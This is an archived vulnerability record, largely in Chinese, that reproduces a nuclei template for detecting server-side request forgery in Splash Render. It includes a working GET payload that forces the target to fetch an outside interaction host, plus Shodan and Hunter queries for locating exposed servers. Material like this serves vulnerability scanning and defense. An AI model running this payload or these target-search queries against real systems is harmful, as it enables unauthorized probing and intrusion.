---
title: 'splash-render-ssrf: Splash Render - SSRF'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Splash Render
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/splash/splash-render-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/zINFHW66DLilCaevrhy02PTvJnXH0ynPDq3l2PoYHX3X-ZJLuAAWBHDNlL94Ka6uxK829Jb37PEk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/splash/splash-render-ssrf.yaml
- https://s4e.io/tools/splash-ssrf
- https://b1ngz.github.io/splash-ssrf-to-get-server-root-privilege/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.4.1
---

# splash-render-ssrf: Splash Render - SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zINFHW66DLilCaevrhy02PTvJnXH0ynPDq3l2PoYHX3X-ZJLuAAWBHDNlL94Ka6uxK829Jb37PEk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Splash Render
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Splash Render is vulnerable to Server-Side Request Forgery (SSRF) Vulnerability.

## PoC

```yaml
id: splash-render-ssrf

info:
  name: Splash Render - SSRF
  author: pwnhxl
  severity: high
  description: Splash Render is vulnerable to Server-Side Request Forgery (SSRF) Vulnerability.
  reference:
    - https://github.com/scrapinghub/splash
    - https://b1ngz.github.io/splash-ssrf-to-get-server-root-privilege/
  classification:
    cwe-id: CWE-99,CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Splash"
    hunter-query: web.title="Splash" && header="TwistedWeb"
  tags: splash,ssrf,oast,oss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/render.html?url=https://oast.live"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Interactsh Server'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009d327319733c324239214c2314c31dd629454feabe4338cdcfeafd868bee464d02200a57589ba1d64b17bdfc73260cfb085790e906fdf2c258bbb9a8538a751f9733:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_splash-render-ssrf-splash-render-ssrf.yaml`](../../pocs/2025/2025_splash-render-ssrf-splash-render-ssrf.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/splash/splash-render-ssrf.yaml
- https://s4e.io/tools/splash-ssrf
- https://b1ngz.github.io/splash-ssrf-to-get-server-root-privilege/
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.4.1
